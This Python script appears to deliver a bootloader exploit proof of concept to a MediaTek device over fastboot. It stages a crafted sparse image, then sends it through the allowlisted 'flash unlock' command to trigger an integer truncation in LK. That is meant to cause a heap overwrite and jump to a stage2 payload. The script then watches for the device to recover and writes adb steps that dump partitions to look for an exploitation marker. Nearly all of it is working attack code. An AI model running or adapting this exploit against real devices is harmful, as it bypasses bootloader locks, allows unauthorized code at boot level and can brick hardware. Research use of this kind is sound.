#!/usr/bin/env python3
"""Device run: sparse-FILL PoC delivered via the allowlisted flash:unlock carrier.

Route (statically established on the running 2022 LK build):
  flash:unlock (allowlisted locked) -> FUN_41e1e569 -> sparse magic match ->
  FUN_41e1e100 chunk proc -> FILL blk_sz=0xFFFFFFC1 -> alloc truncates to 0 ->
  12B floor chunk -> ~4GB ascending paint (value 0x44FFF061 = stage2 entry).

Expected outcomes:
  A) fastboot flash hangs (paint running / LK halted)  -> power-cycle -> verify
  B) remote error before parse (route wrong)           -> capture, re-analyze
  C) fastboot OKAYs (no hang, no error)                -> parse ran clean?? verify
Post-test verification: adb to booted system, dd the unlock staging area,
grep for stage2's persistent marker 'LK-PWNED-EXEC-PROOF' (0x44FFF0C0 write).

Usage: python3 run_device_chain.py --run
"""
from __future__ import annotations
import hashlib, json, subprocess, sys, time
from pathlib import Path

HERE = Path(".")
POC = HERE / "sparse_poc_lidar.bin"
STAGE2 = HERE / "stage2.bin"
POC_SHA = "16581f4c500c574348fb31b09227ce4739df97c4e655a2ae4b4a32811c678864"
STAGE2_SHA = "d4f672b4814153e64befc46141f4eab966a544bd0b41a7b09d2ea8cd33e7b66f"
RUN = HERE / ("device-runs/" + time.strftime("%Y%m%dT%H%M%SZ") + "-sparse-unlock")
MARKER = b"LK-PWNED-EXEC-PROOF"


def sh(cmd, timeout=120):
    p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    return p.returncode, (p.stdout or "") + (p.stderr or "")


def main() -> int:
    if "--run" not in sys.argv:
        print(__doc__); return 2
    assert hashlib.sha256(POC.read_bytes()).hexdigest() == POC_SHA, "poc pin"
    assert hashlib.sha256(STAGE2.read_bytes()).hexdigest() == STAGE2_SHA, "stage2 pin"
    RUN.mkdir(parents=True, exist_ok=True)
    log = (RUN / "run.log").open("w")

    def L(m):
        line = f"[{time.strftime('%H:%M:%S')}] {m}"
        print(line, flush=True); log.write(line + "\n"); log.flush()

    rc, out = sh(["fastboot", "devices"], 15)
    if "<serial>" not in out:
        L(f"ABORT: device absent ({out.strip()})"); return 2
    L("device present, in fastboot")

    rc, out = sh(["fastboot", "stage", str(POC)], 60)
    L(f"stage: rc={rc} out={out.strip()!r}")
    if "OKAY" not in out:
        L("ABORT: download failed"); return 3

    # THE TRIGGER: sparse magic diverts to FUN_41e1e100 before unlock verify
    L("FIRING: fastboot flash unlock sparse_poc_lidar.bin (timeout 30s)")
    t0 = time.time()
    try:
        rc, out = sh(["fastboot", "flash", "unlock", str(POC)], 30)
        dt = time.time() - t0
        L(f"flash unlock: rc={rc} dt={dt:.1f}s out={out.strip()!r}")
        hung = False
    except subprocess.TimeoutExpired:
        hung = True
        L("flash unlock: TIMEOUT after 30s -> LK halted mid-paint (outcome A)")

    (RUN / "trigger.json").write_text(json.dumps(
        {"hung": hung, "rc": None if hung else rc, "out": None if hung else out}, indent=2))

    if hung:
        L("RECOVERY: power-cycle the unit now (unplug/replug or power button).")
        L("Waiting up to 300s for MTK USB / reboot evidence...")
        t0 = time.monotonic()
        while time.monotonic() - t0 < 300:
            _, lsusb = sh(["lsusb"], 5)
            if "0e8d" in lsusb:
                L(f"MTK USB visible at {time.monotonic()-t0:.0f}s: "
                  f"{[l.strip() for l in lsusb.splitlines() if '0e8d' in l]}")
                break
            time.sleep(3)
        else:
            L("no MTK USB change observed in 300s (may have booted straight to Linux)")

    # post-test verification instructions + readiness probe
    (RUN / "VERIFY.md").write_text(
        "# Verification\n\nAfter the unit boots to Linux (adb over tcp):\n\n"
        "  adb connect 192.168.0.100:5555\n"
        "  adb root\n"
        "  adb shell dd if=/dev/block/mmcblk0p8 of=/tmp/unlock.bin   # unlock/misc staging slot\n"
        "  adb shell dd if=/dev/block/mmcblk0 skip=2048 count=64 of=/tmp/lba0.bin\n"
        "  # pull both and grep locally for: LK-PWNED-EXEC-PROOF\n\n"
        f"Marker bytes: {MARKER!r} (stage2 writes it via FUN_41e13bfc at 0x44FFF0C0)\n")
    L(f"run dir: {RUN}")
    L("verdict: outcome " + ("A (hang->halt->power-cycle)" if hung else
                              f"C/B (fastboot responded rc={rc})"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
